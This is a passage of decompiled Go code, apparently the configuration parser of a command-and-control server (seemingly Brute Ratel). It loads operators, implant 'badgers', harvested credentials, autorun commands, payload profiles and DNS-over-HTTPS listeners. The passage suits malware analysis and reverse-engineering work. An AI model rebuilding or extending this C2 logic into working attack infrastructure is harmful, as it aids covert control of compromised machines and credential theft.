  __int64 v941; // [rsp+2B0h] [rbp-2E0h]
  void *v942; // [rsp+2B8h] [rbp-2D8h]
  __int64 v943; // [rsp+2C0h] [rbp-2D0h]
  __int64 v944; // [rsp+2C8h] [rbp-2C8h]
  __int64 v945; // [rsp+2D0h] [rbp-2C0h]
  __int64 v946; // [rsp+2D8h] [rbp-2B8h]
  __int64 v947; // [rsp+2E0h] [rbp-2B0h]
  void *v948; // [rsp+2E8h] [rbp-2A8h]
  void *v949; // [rsp+2F0h] [rbp-2A0h]
  void *v950; // [rsp+2F8h] [rbp-298h]
  void *v951; // [rsp+300h] [rbp-290h]
  void *v952; // [rsp+308h] [rbp-288h]
  uint8 *v953; // [rsp+310h] [rbp-280h]
  __int64 v954; // [rsp+318h] [rbp-278h]
  __int64 v955; // [rsp+320h] [rbp-270h]
  __int64 v956; // [rsp+328h] [rbp-268h]
  __int64 v957; // [rsp+330h] [rbp-260h]
  __int64 v958; // [rsp+338h] [rbp-258h]
  _QWORD *v959; // [rsp+340h] [rbp-250h]
  _QWORD *v960; // [rsp+348h] [rbp-248h]
  __int64 v961; // [rsp+350h] [rbp-240h]
  __int64 v962; // [rsp+358h] [rbp-238h]
  __int64 v963; // [rsp+360h] [rbp-230h]
  __int64 v964; // [rsp+368h] [rbp-228h]
  __int64 v965; // [rsp+370h] [rbp-220h]
  __int64 v966; // [rsp+378h] [rbp-218h]
  __int64 v967; // [rsp+380h] [rbp-210h]
  __int64 v968; // [rsp+388h] [rbp-208h]
  __int64 v969; // [rsp+390h] [rbp-200h]
  char *v970; // [rsp+398h] [rbp-1F8h]
  __int64 v971; // [rsp+3A0h] [rbp-1F0h]
  __int64 v972; // [rsp+3A8h] [rbp-1E8h]
  __int64 v973; // [rsp+3B0h] [rbp-1E0h]
  __int64 v974; // [rsp+3B8h] [rbp-1D8h]
  __int64 v975; // [rsp+3C0h] [rbp-1D0h]
  __int64 v976; // [rsp+3C8h] [rbp-1C8h]
  __int64 v977; // [rsp+3D0h] [rbp-1C0h]
  __int64 v978; // [rsp+3D8h] [rbp-1B8h]
  __int64 v979; // [rsp+3E0h] [rbp-1B0h]
  _QWORD *v980; // [rsp+3E8h] [rbp-1A8h]
  __int64 v981; // [rsp+3F0h] [rbp-1A0h]
  __int64 v982; // [rsp+3F8h] [rbp-198h]
  __int64 v983; // [rsp+400h] [rbp-190h]
  uintptr v984; // [rsp+408h] [rbp-188h]
  void *v985; // [rsp+410h] [rbp-180h]
  __int64 v986; // [rsp+418h] [rbp-178h]
  void *v987; // [rsp+420h] [rbp-170h]
  void *v988; // [rsp+428h] [rbp-168h]
  __int64 v989; // [rsp+430h] [rbp-160h]
  _QWORD *v990; // [rsp+438h] [rbp-158h]
  _QWORD *v991; // [rsp+440h] [rbp-150h]
  char *v992; // [rsp+448h] [rbp-148h]
  char *v993; // [rsp+450h] [rbp-140h]
  char *v994; // [rsp+458h] [rbp-138h]
  char *v995; // [rsp+460h] [rbp-130h]
  void *v996; // [rsp+468h] [rbp-128h]
  void *v997; // [rsp+470h] [rbp-120h]
  __int64 v998; // [rsp+478h] [rbp-118h]
  __int64 v999; // [rsp+480h] [rbp-110h]
  char *v1000; // [rsp+488h] [rbp-108h]
  __int64 v1001; // [rsp+490h] [rbp-100h]
  __int128 v1002; // [rsp+498h] [rbp-F8h] BYREF
  __int128 v1003; // [rsp+4A8h] [rbp-E8h] BYREF
  __int128 v1004; // [rsp+4B8h] [rbp-D8h]
  _QWORD v1005[12]; // [rsp+4C8h] [rbp-C8h] BYREF
  _QWORD v1006[13]; // [rsp+528h] [rbp-68h] BYREF
  __int64 v1007; // [rsp+598h] [rbp+8h]
  `struct { F uintptr; .autotmp_531 string }` *v1008; // 0:rax.8
  $33484C10A0EBE053485FF0C3276BF33D *v1009; // 0:rax.8
  __QWORD__BYTE v1010; // 0:kr00_16.16
  __QWORD__BYTE v1011; // 0:kr10_16.16
  __QWORD__BYTE v1012; // 0:kr20_16.16
  _2__QWORDs v1013; // 0:kr30_16.16
  __QWORD__BYTE v1014; // 0:kr40_16.16
  __QWORD__BYTE v1015; // 0:kr50_16.16
  _2__QWORDs v1016; // 0:kr60_16.16
  __QWORD__BYTE v1017; // 0:kr70_16.16
  _2__QWORDs v1018; // 0:kr80_16.16
  __QWORD__BYTE v1019; // 0:kr90_16.16
  _2__QWORDs v1020; // 0:krA0_16.16
  __QWORD__BYTE v1021; // 0:krB0_16.16
  _2__QWORDs v1022; // 0:krC0_16.16
  __QWORD__BYTE v1023; // 0:krD0_16.16
  __QWORD__BYTE v1024; // 0:krE0_16.16
  __QWORD__BYTE v1025; // 0:krF0_16.16
  __QWORD__BYTE v1026; // 0:kr100_16.16
  __QWORD__BYTE v1027; // 0:kr110_16.16
  _2__QWORDs v1028; // 0:kr120_16.16
  __QWORD__BYTE v1029; // 0:kr130_16.16
  _2__QWORDs v1030; // 0:kr140_16.16
  _2__QWORDs v1031; // 0:kr150_16.16
  _2__QWORDs v1032; // 0:kr160_16.16
  __QWORD__BYTE v1033; // 0:kr180_16.16
  __QWORD__BYTE v1034; // 0:kr190_16.16
  __QWORD__BYTE v1035; // 0:kr1A0_16.16
  __QWORD__BYTE v1036; // 0:kr1B0_16.16
  __QWORD__BYTE v1037; // 0:kr1C0_16.16
  __QWORD__BYTE v1038; // 0:kr1D0_16.16
  __QWORD__BYTE v1039; // 0:kr1E0_16.16
  __QWORD__BYTE v1040; // 0:kr1F0_16.16
  __QWORD__BYTE v1041; // 0:kr200_16.16
  __QWORD__BYTE v1042; // 0:kr210_16.16
  __QWORD__BYTE v1043; // 0:kr220_16.16
  __QWORD__BYTE v1044; // 0:kr230_16.16
  __QWORD__BYTE v1045; // 0:kr240_16.16
  _2__QWORDs v1046; // 0:kr250_16.16
  _2__QWORDs v1047; // 0:kr260_16.16
  __QWORD__BYTE v1048; // 0:kr2B0_16.16
  __QWORD__BYTE v1049; // 0:kr2C0_16.16
  __QWORD__BYTE v1050; // 0:kr2D0_16.16
  __QWORD__BYTE v1051; // 0:kr2E0_16.16
  __QWORD__BYTE v1052; // 0:kr300_16.16
  __QWORD__BYTE v1053; // 0:kr310_16.16
  __QWORD__BYTE v1054; // 0:kr320_16.16
  __QWORD__BYTE v1055; // 0:kr330_16.16
  __QWORD__BYTE v1056; // 0:kr340_16.16
  __QWORD__BYTE v1057; // 0:kr350_16.16
  __QWORD__BYTE v1058; // 0:kr360_16.16
  __QWORD__BYTE v1059; // 0:kr380_16.16
  _2__QWORDs v1060; // 0:kr3A0_16.16
  _2__QWORDs v1061; // 0:kr3B0_16.16
  _2__QWORDs v1062; // 0:kr3C0_16.16

  while ( (unsigned __int64)&v873 <= *(_QWORD *)(v1 + 16) )
  {
    v1007 = a1;
    runtime.morestack_noctxt(a1);
    a1 = v1007;
  }
  v1001 = a1;
  v1010 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, a1, "c2_handler", 10);
  if ( v1010._1 != 0 )
  {
    if ( *(RTYPE **)v1010._0 == &RTYPE_string )
    {
      v2 = *(void ***)(v1010._0 + 8LL);
      v3 = *v2;
      v4 = v2[1];
    }
    else
    {
      v3 = nullptr;
      v4 = nullptr;
    }
    if ( *(RTYPE **)v1010._0 == &RTYPE_string )
    {
      v5 = (void **)qword_B59028;
      *(_QWORD *)(qword_B59028 + 8) = v4;
      if ( dword_B89DB0 != 0 )
      {
        v6 = runtime.gcWriteBarrier2();
        *v6 = v3;
        v6[1] = *v5;
      }
      *v5 = v3;
    }
    else
    {
      v1002 = 0;
      v7 = runtime.convTstring(sC2Handler00008.str, sC2Handler00008.len);
      *(_QWORD *)&v1002 = &RTYPE_string;
      *((_QWORD *)&v1002 + 1) = v7;
      log.Fatalf("Error: 'c2_handler' key needs to be a string. Eg: \n%s", 53, &v1002, 1, 1);
    }
  }
  else
  {
    v1002 = 0;
    v8 = runtime.convTstring(sC2Handler00008.str, sC2Handler00008.len);
    *(_QWORD *)&v1002 = &RTYPE_string;
    *((_QWORD *)&v1002 + 1) = v8;
    log.Fatalf("Error: 'c2_handler' key not found. Eg: \n%s", 42, &v1002, 1, 1);
  }
  v1011 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "admin_list", 10);
  if ( v1011._1 != 0 )
  {
    if ( *(RTYPE **)v1011._0 == &`RTYPE_map[string]interface {}` )
      v9 = *(_QWORD *)(v1011._0 + 8LL);
    else
      v9 = 0;
    if ( *(RTYPE **)v1011._0 == &`RTYPE_map[string]interface {}` )
    {
      memset(v1006, 0, 96);
      runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v9, v1006);
      while ( v1006[0] != 0 )
      {
        v844 = (void **)qword_B59030;
        v845 = *(void **)v1006[0];
        v846 = *(void ***)(v1006[1] + 8LL);
        v847 = *(RTYPE **)v1006[1];
        *(_QWORD *)(qword_B59030 + 8) = *(_QWORD *)(v1006[0] + 8LL);
        if ( dword_B89DB0 != 0 )
        {
          v848 = runtime.gcWriteBarrier2();
          *v848 = v845;
          v848[1] = *v844;
        }
        *v844 = v845;
        if ( v847 == &RTYPE_string )
        {
          v849 = *v846;
          v850 = v846[1];
        }
        else
        {
          v850 = nullptr;
          v849 = nullptr;
        }
        v851 = (void **)qword_B59038;
        *(_QWORD *)(qword_B59038 + 8) = v850;
        if ( dword_B89DB0 != 0 )
        {
          v852 = runtime.gcWriteBarrier2();
          *v852 = v849;
          v852[1] = *v851;
        }
        *v851 = v849;
        if ( v847 != &RTYPE_string )
        {
          v1002 = 0;
          v853 = runtime.convTstring(sAdminListAdmin.str, sAdminListAdmin.len);
          *(_QWORD *)&v1002 = &RTYPE_string;
          *((_QWORD *)&v1002 + 1) = v853;
          log.Fatalf("Error: 'user and password' needs to be a string. Eg: \n%s", 56, &v1002, 1, 1);
        }
        runtime.mapiternext(v1006);
      }
    }
    else
    {
      v1002 = 0;
      v10 = runtime.convTstring(sAdminListAdmin.str, sAdminListAdmin.len);
      *(_QWORD *)&v1002 = &RTYPE_string;
      *((_QWORD *)&v1002 + 1) = v10;
      log.Fatalf("Error: 'admin_list' key needs to be an object. Eg: \n%s", 54, &v1002, 1, 1);
    }
  }
  else
  {
    v1002 = 0;
    v11 = runtime.convTstring(sAdminListAdmin.str, sAdminListAdmin.len);
    *(_QWORD *)&v1002 = &RTYPE_string;
    *((_QWORD *)&v1002 + 1) = v11;
    log.Fatalf("Error: 'admin_list' key not found. Eg: \n%s", 42, &v1002, 1, 1);
  }
  v1012 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "user_list", 9);
  if ( v1012._1 != 0 )
  {
    if ( *(RTYPE **)v1012._0 == &`RTYPE_map[string]interface {}` )
      v12 = *(_QWORD *)(v1012._0 + 8LL);
    else
      v12 = 0;
    if ( *(RTYPE **)v1012._0 == &`RTYPE_map[string]interface {}` )
    {
      memset(v1006, 0, 96);
      runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v12, v1006);
      while ( v1006[0] != 0 )
      {
        v929 = *(RTYPE **)v1006[1];
        if ( v929 == &RTYPE_string )
        {
          v836 = *(char ***)(v1006[1] + 8LL);
          v837 = *v836;
          v838 = (__int64)v836[1];
        }
        else
        {
          v838 = 0;
          v837 = nullptr;
        }
        v930 = v838;
        v1000 = v837;
        v839 = (void **)runtime.mapassign_faststr(
                          &`RTYPE_map[string]string`,
                          qword_B590A8,
                          *(_QWORD *)v1006[0],
                          *(_QWORD *)(v1006[0] + 8LL));
        v839[1] = (void *)v930;
        if ( dword_B89DB0 != 0 )
        {
          v842 = runtime.gcWriteBarrier2();
          v841 = v1000;
          *v842 = v1000;
          v842[1] = *v839;
          v840 = v929 == &RTYPE_string;
        }
        else
        {
          v840 = v929 == &RTYPE_string;
          v841 = v1000;
        }
        *v839 = v841;
        if ( !v840 )
        {
          v1002 = 0;
          v843 = runtime.convTstring(sUserListBruteB.str, sUserListBruteB.len);
          *(_QWORD *)&v1002 = &RTYPE_string;
          *((_QWORD *)&v1002 + 1) = v843;
          log.Fatalf("Error: 'user and password' needs to be a string. Eg: \n%s", 56, &v1002, 1, 1);
        }
        runtime.mapiternext(v1006);
      }
    }
    else
    {
      v1002 = 0;
      v13 = runtime.convTstring(sUserListBruteB.str, sUserListBruteB.len);
      *(_QWORD *)&v1002 = &RTYPE_string;
      *((_QWORD *)&v1002 + 1) = v13;
      log.Fatalf("Error: 'user_list' key needs to be an object. Eg: \n%s", 53, &v1002, 1, 1);
    }
  }
  if ( qword_B590A8 != 0 )
    v14 = *(_QWORD *)qword_B590A8;
  else
    v14 = 0;
  v1002 = 0;
  v15 = runtime.convT64(v14 + 1);
  *(_QWORD *)&v1002 = &RTYPE_int;
  *((_QWORD *)&v1002 + 1) = v15;
  v1013 = fmt.Sprintf("Loaded %d operator(s)", 21, &v1002, 1, 1);
  main.verbosity_logger(v1013._0, v1013._1);
  v1014 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "validate_useragent", 18);
  if ( v1014._1 != 0 )
  {
    if ( *(RTYPE **)v1014._0 == &RTYPE_bool )
    {
      byte_B89828 = **(_BYTE **)(v1014._0 + 8LL);
    }
    else
    {
      v1002 = 0;
      v16 = runtime.convTstring(sValidateUserag_0.str, sValidateUserag_0.len);
      *(_QWORD *)&v1002 = &RTYPE_string;
      *((_QWORD *)&v1002 + 1) = v16;
      log.Fatalf("Error: 'validate_useragent' key needs to be a boolean. Eg: \n%s", 62, &v1002, 1, 1);
    }
  }
  if ( byte_B89828 != 0 )
    runtime.newproc(off_895750);
  else
    runtime.newproc(off_895758);
  v1015 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "file_upload_chunk", 17);
  if ( v1015._1 != 0 )
  {
    v17 = *(RTYPE **)v1015._0 == &RTYPE_float64 ? **(double **)(v1015._0 + 8LL) : 0.0;
    if ( *(RTYPE **)v1015._0 == &RTYPE_float64 )
    {
      qword_B898D8 = (__int64)v17;
      v1002 = 0;
      v18 = runtime.convT64((__int64)v17);
      *(_QWORD *)&v1002 = &RTYPE_int64;
      *((_QWORD *)&v1002 + 1) = v18;
      v1016 = fmt.Sprintf("File upload chunk size is set to '%d' bytes", 43, &v1002, 1, 1);
      v930 = v1016._1;
      v1000 = (char *)v1016._0;
      v1008 = (`struct { F uintptr; .autotmp_531 string }` *)runtime.newobject(&`RTYPE_struct { F uintptr; .autotmp_531 string }`);
      v1008->.F = (uintptr)main.ratel_config_parser.func3;
      v1008->.autotmp_531.len = v930;
      if ( dword_B89DB0 != 0 )
      {
        v20 = runtime.gcWriteBarrier1();
        v19 = (uint8 *)v1000;
        *v20 = v1000;
      }
      else
      {
        v19 = (uint8 *)v1000;
      }
      v1008->.autotmp_531.str = v19;
      runtime.newproc(v1008);
    }
  }
  v1017 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "badgers", 7);
  if ( v1017._1 != 0 )
  {
    if ( *(RTYPE **)v1017._0 == &`RTYPE_map[string]interface {}` )
      v21 = *(__int64 **)(v1017._0 + 8LL);
    else
      v21 = nullptr;
    if ( *(RTYPE **)v1017._0 == &`RTYPE_map[string]interface {}` )
    {
      if ( dword_B89DB0 != 0 )
      {
        v22 = runtime.gcWriteBarrier2();
        *v22 = v21;
        v22[1] = (void *)qword_B590B0;
      }
      qword_B590B0 = (__int64)v21;
      if ( v21 != nullptr )
        v23 = *v21;
      else
        v23 = 0;
      v1002 = 0;
      v24 = runtime.convT64(v23);
      *(_QWORD *)&v1002 = &RTYPE_int;
      *((_QWORD *)&v1002 + 1) = v24;
      v1018 = fmt.Sprintf("Loaded %d badger(s)", 19, &v1002, 1, 1);
      main.verbosity_logger(v1018._0, v1018._1);
    }
    else
    {
      v1002 = 0;
      v25 = runtime.convTstring(sBadgersB0IdO.str, sBadgersB0IdO.len);
      *(_QWORD *)&v1002 = &RTYPE_string;
      *((_QWORD *)&v1002 + 1) = v25;
      log.Fatalf("Error: 'badgers' key needs to be an object. Eg: \n%s", 51, &v1002, 1, 1);
    }
  }
  v1019 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "credentials", 11);
  if ( v1019._1 != 0 )
  {
    if ( *(RTYPE **)v1019._0 == &`RTYPE_[]interface {}` )
    {
      v26 = *(__int64 **)(v1019._0 + 8LL);
      v27 = *v26;
      v28 = v26[1];
      v29 = v26[2];
    }
    else
    {
      v28 = 0;
      v27 = 0;
      v29 = 0;
    }
    if ( *(RTYPE **)v1019._0 == &`RTYPE_[]interface {}` )
    {
      qword_B59AD8 = v28;
      qword_B59AE0 = v29;
      if ( dword_B89DB0 != 0 )
      {
        v30 = runtime.gcWriteBarrier2();
        *v30 = (void *)v27;
        v30[1] = (void *)qword_B59AD0;
      }
      qword_B59AD0 = v27;
      v1002 = 0;
      v31 = runtime.convT64(v28);
      *(_QWORD *)&v1002 = &RTYPE_int;
      *((_QWORD *)&v1002 + 1) = v31;
      v1020 = fmt.Sprintf("Loaded %d harvested credential(s)", 33, &v1002, 1, 1);
      main.verbosity_logger(v1020._0, v1020._1);
    }
    else
    {
      v1002 = 0;
      v32 = runtime.convTstring(sCredentialsCre.str, sCredentialsCre.len);
      *(_QWORD *)&v1002 = &RTYPE_string;
      *((_QWORD *)&v1002 + 1) = v32;
      log.Fatalf("Error: 'credentials' key needs to be an array. Eg: \n%s", 54, &v1002, 1, 1);
    }
  }
  v1021 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "autoruns", 8);
  if ( v1021._1 != 0 )
  {
    if ( *(RTYPE **)v1021._0 == &`RTYPE_[]interface {}` )
    {
      v33 = *(__int64 **)(v1021._0 + 8LL);
      v34 = *v33;
      v35 = v33[1];
      v36 = v33[2];
    }
    else
    {
      v36 = 0;
      v35 = 0;
      v34 = 0;
    }
    if ( *(RTYPE **)v1021._0 == &`RTYPE_[]interface {}` )
    {
      v37 = runtime.convTslice(v34, v35, v36);
      v38 = main.interface2slice((__int64)&`RTYPE_[]interface {}`, v37);
      qword_B59A78 = v39;
      qword_B59A80 = v40;
      if ( dword_B89DB0 != 0 )
      {
        v41 = runtime.gcWriteBarrier2();
        *v41 = v38;
        v41[1] = (void *)qword_B59A70;
      }
      qword_B59A70 = (__int64)v38;
      v1002 = 0;
      v42 = runtime.convT64(v39);
      *(_QWORD *)&v1002 = &RTYPE_int;
      *((_QWORD *)&v1002 + 1) = v42;
      v1022 = fmt.Sprintf("Loaded %d command(s) to autorun", 31, &v1002, 1, 1);
      main.verbosity_logger(v1022._0, v1022._1);
    }
    else
    {
      v1002 = 0;
      v43 = runtime.convTstring(sAutorunsSetChi.str, sAutorunsSetChi.len);
      *(_QWORD *)&v1002 = &RTYPE_string;
      *((_QWORD *)&v1002 + 1) = v43;
      log.Fatalf("Error: 'autoruns' key needs to be an array. Eg: \n%s", 51, &v1002, 1, 1);
    }
  }
  v1023 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "click_script", 12);
  if ( v1023._1 != 0 )
  {
    if ( *(RTYPE **)v1023._0 == &`RTYPE_map[string]interface {}` )
      v44 = *(_QWORD *)(v1023._0 + 8LL);
    else
      v44 = 0;
    if ( *(RTYPE **)v1023._0 == &`RTYPE_map[string]interface {}` )
    {
      memset(v1006, 0, 96);
      runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v44, v1006);
      while ( v1006[0] != 0 )
      {
        v827 = *(_QWORD *)v1006[1];
        v941 = *(_QWORD *)v1006[0];
        v874 = *(_QWORD *)(v1006[0] + 8LL);
        v828 = main.interface2slice(v827, *(_QWORD *)(v1006[1] + 8LL));
        v883 = v829;
        v885 = v830;
        v950 = v828;
        v831 = (void **)runtime.mapassign_faststr(&`RTYPE_map[string][]string`, qword_B59080, v941, v874);
        v831[1] = v883;
        v831[2] = v885;
        if ( dword_B89DB0 != 0 )
        {
          v833 = runtime.gcWriteBarrier2();
          v832 = v950;
          *v833 = v950;
          v833[1] = *v831;
        }
        else
        {
          v832 = v950;
        }
        *v831 = v832;
        runtime.mapiternext(v1006);
      }
      if ( qword_B59080 != 0 )
        v834 = *(_QWORD *)qword_B59080;
      else
        v834 = 0;
      v1002 = 0;
      v835 = runtime.convT64(v834);
      *(_QWORD *)&v1002 = &RTYPE_int;
      *((_QWORD *)&v1002 + 1) = v835;
      v1062 = fmt.Sprintf("Loaded %d clickscript(s)", 24, &v1002, 1, 1);
      main.verbosity_logger(v1062._0, v1062._1);
    }
    else
    {
      v1002 = 0;
      v45 = runtime.convTstring(sClickScriptDis.str, sClickScriptDis.len);
      *(_QWORD *)&v1002 = &RTYPE_string;
      *((_QWORD *)&v1002 + 1) = v45;
      log.Fatalf("Error: 'click_script' key needs to be an object. Eg: \n%s", 56, &v1002, 1, 1);
    }
  }
  v1024 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "ssl_cert", 8);
  LOBYTE(v854) = v1024._1;
  if ( v1024._1 != 0 )
  {
    if ( *(RTYPE **)v1024._0 == &RTYPE_string )
    {
      v47 = *(__int64 **)(v1024._0 + 8LL);
      v48 = *v47;
      v49 = v47[1];
    }
    else
    {
      v48 = 0;
      v49 = 0;
    }
    if ( *(RTYPE **)v1024._0 == &RTYPE_string )
    {
      v50 = (__int64 *)qword_B59048;
      *(_QWORD *)(qword_B59048 + 8) = v49;
      if ( dword_B89DB0 != 0 )
      {
        v51 = runtime.gcWriteBarrier2();
        *v51 = (void *)v48;
        v49 = *v50;
        v51[1] = (void *)*v50;
      }
      *v50 = v48;
      main.verify_ssl_certificate((__int64)v50, v854, v49, v46, v48);
    }
    else
    {
      v1002 = 0;
      v52 = runtime.convTstring(sSslCertCertPem.str, sSslCertCertPem.len);
      *(_QWORD *)&v1002 = &RTYPE_string;
      *((_QWORD *)&v1002 + 1) = v52;
      log.Fatalf("Error: 'ssl_cert' key needs to be a string (path to ssl certificate). Eg: \n%s", 77, &v1002, 1, 1);
    }
  }
  v1025 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "ssl_key", 7);
  if ( v1025._1 != 0 )
  {
    if ( *(RTYPE **)v1025._0 == &RTYPE_string )
    {
      v53 = *(void ***)(v1025._0 + 8LL);
      v54 = *v53;
      v55 = v53[1];
    }
    else
    {
      v54 = nullptr;
      v55 = nullptr;
    }
    if ( *(RTYPE **)v1025._0 == &RTYPE_string )
    {
      v56 = (void **)qword_B59050;
      *(_QWORD *)(qword_B59050 + 8) = v55;
      if ( dword_B89DB0 != 0 )
      {
        v57 = runtime.gcWriteBarrier2();
        *v57 = v54;
        v57[1] = *v56;
      }
      *v56 = v54;
    }
    else
    {
      v1002 = 0;
      v58 = runtime.convTstring(sSslCertCertPem.str, sSslCertCertPem.len);
      *(_QWORD *)&v1002 = &RTYPE_string;
      *((_QWORD *)&v1002 + 1) = v58;
      log.Fatalf("Error: 'ssl_key' key needs to be a string (path to ssl key). Eg: \n%s", 68, &v1002, 1, 1);
    }
  }
  v1026 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "payload_config", 14);
  if ( v1026._1 != 0 )
  {
    if ( *(RTYPE **)v1026._0 == &`RTYPE_map[string]interface {}` )
      v59 = *(_QWORD *)(v1026._0 + 8LL);
    else
      v59 = 0;
    if ( *(RTYPE **)v1026._0 == &`RTYPE_map[string]interface {}` )
    {
      memset(v1006, 0, 96);
      runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v59, v1006);
      while ( v1006[0] != 0 )
      {
        if ( *(RTYPE **)v1006[1] != &`RTYPE_map[string]interface {}` )
          runtime.panicdottypeE(*(_QWORD *)v1006[1], &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
        v940 = *(_QWORD *)v1006[0];
        v873 = *(_QWORD *)(v1006[0] + 8LL);
        v934 = *(void **)(v1006[1] + 8LL);
        v824 = (_QWORD *)runtime.mapassign_faststr(&`RTYPE_map[string]interface {}`, qword_B59108, v940, v873);
        *v824 = &`RTYPE_map[string]interface {}`;
        if ( dword_B89DB0 != 0 )
        {
          v826 = runtime.gcWriteBarrier2();
          v825 = v934;
          *v826 = v934;
          v826[1] = (void *)v824[1];
        }
        else
        {
          v825 = v934;
        }
        v824[1] = v825;
        v1002 = 0;
        v823 = runtime.convTstring(v940, v873);
        *(_QWORD *)&v1002 = &RTYPE_string;
        *((_QWORD *)&v1002 + 1) = v823;
        v1061 = fmt.Sprintf("Loaded profile '%s'", 19, &v1002, 1, 1);
        main.verbosity_logger(v1061._0, v1061._1);
        runtime.mapiternext(v1006);
      }
    }
    else
    {
      v1002 = 0;
      v60 = runtime.convTstring(sPayloadConfigT.str, sPayloadConfigT.len);
      *(_QWORD *)&v1002 = &RTYPE_string;
      *((_QWORD *)&v1002 + 1) = v60;
      log.Fatalf("Error: 'payload_config' key needs to be an object. Eg: \n%s", 58, &v1002, 1, 1);
    }
  }
  v1027 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, v1001, "listeners", 9);
  if ( v1027._1 != 0 )
  {
    if ( *(RTYPE **)v1027._0 == &`RTYPE_map[string]interface {}` )
      v61 = *(_QWORD *)(v1027._0 + 8LL);
    else
      v61 = 0;
    if ( *(RTYPE **)v1027._0 != &`RTYPE_map[string]interface {}` )
    {
      v1002 = 0;
      v62 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
      *(_QWORD *)&v1002 = &RTYPE_string;
      *((_QWORD *)&v1002 + 1) = v62;
      log.Fatalf("Error: 'listeners' key needs to be an object. Eg: \n%s", 53, &v1002, 1, 1);
      goto LABEL_115;
    }
    memset(v1006, 0, 96);
    runtime.mapiterinit(&`RTYPE_map[string]interface {}`, v61, v1006);
    while ( 1 )
    {
      if ( v1006[0] == 0 )
      {
        if ( qword_B59100 != 0 )
          v821 = *(_QWORD *)qword_B59100;
        else
          v821 = 0;
        v1002 = 0;
        v822 = runtime.convT64(v821);
        *(_QWORD *)&v1002 = &RTYPE_int;
        *((_QWORD *)&v1002 + 1) = v822;
        v1060 = fmt.Sprintf("Loaded %d listener(s)", 21, &v1002, 1, 1);
        main.verbosity_logger(v1060._0, v1060._1);
        break;
      }
      if ( *(RTYPE **)v1006[1] != &`RTYPE_map[string]interface {}` )
        runtime.panicdottypeE(*(_QWORD *)v1006[1], &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
      v872 = *(_QWORD *)(v1006[0] + 8LL);
      v939 = *(uint8 **)v1006[0];
      v933 = *(_QWORD *)(v1006[1] + 8LL);
      v179 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "dnshost-lntdll", 7);
      if ( *(RTYPE **)v179 == &RTYPE_string )
      {
        v180 = *(__int64 **)(v179 + 8);
        v181 = *v180;
        v182 = v180[1];
        v183 = 3;
        v184 = (char *)&unk_84C150;
      }
      else
      {
        v183 = 4;
        v184 = "http";
        v182 = 0;
        v181 = 0;
      }
      v898 = v183;
      v981 = v181;
      v909 = v182;
      v970 = v184;
      if ( v183 == 3 && *(_WORD *)v184 == 28260 && v184[2] == 115 )
      {
        v185 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "idleA", 5);
        if ( *(RTYPE **)v185 == &RTYPE_string )
        {
          v186 = *(__int64 **)(v185 + 8);
          v187 = *v186;
          v188 = v186[1];
        }
        else
        {
          v188 = 0;
          v187 = 0;
        }
        if ( *(RTYPE **)v185 != &RTYPE_string )
        {
          v1002 = 0;
          v189 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
          *(_QWORD *)&v1002 = &RTYPE_string;
          *((_QWORD *)&v1002 + 1) = v189;
          log.Fatalf("Error: Invalid or non-existent 'idleA' key in DOH listeners. Eg: \n%s", 68, &v1002, 1, 1);
          v188 = 0;
          v187 = 0;
        }
        v902 = v188;
        v974 = v187;
        v190 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "checkinA", 8);
        if ( *(RTYPE **)v190 == &RTYPE_string )
        {
          v191 = *(__int64 **)(v190 + 8);
          v192 = *v191;
          v193 = v191[1];
        }
        else
        {
          v193 = 0;
          v192 = 0;
        }
        if ( *(RTYPE **)v190 != &RTYPE_string )
        {
          v1002 = 0;
          v194 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
          *(_QWORD *)&v1002 = &RTYPE_string;
          *((_QWORD *)&v1002 + 1) = v194;
          log.Fatalf("Error: Invalid or non-existent 'checkinA' key in DOH listeners. Eg: \n%s", 71, &v1002, 1, 1);
          v193 = 0;
          v192 = 0;
        }
        v983 = v192;
        v915 = v193;
        v195 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "spoofTxt", 8);
        if ( *(RTYPE **)v195 == &RTYPE_string )
        {
          v196 = *(__int64 **)(v195 + 8);
          v197 = *v196;
          v198 = v196[1];
        }
        else
        {
          v198 = 0;
          v197 = 0;
        }
        if ( *(RTYPE **)v195 != &RTYPE_string )
        {
          v1002 = 0;
          v199 = runtime.convTstring(off_B4DEC0, qword_B4DEC8);
          *(_QWORD *)&v1002 = &RTYPE_string;
          *((_QWORD *)&v1002 + 1) = v199;
          log.Fatalf("Error: Invalid or non-existent 'spoofTxt' key in DOH listeners. Eg: \n%s", 71, &v1002, 1, 1);
          v198 = 0;
          v197 = 0;
        }
        v200 = v902;
        v201 = v974;
        v202 = v915;
        v203 = v983;
        v204 = v198;
        v205 = v197;
      }
      else
      {
        v200 = 0;
        v201 = 0;
        v202 = 0;
        v203 = 0;
        v204 = 0;
        v205 = 0;
      }
      v974 = v201;
      v902 = v200;
      v983 = v203;
      v915 = v202;
      v957 = v205;
      v891 = v204;
      v206 = runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, v933, "host", 4);
      if ( *(RTYPE **)v206 == &RTYPE_string )
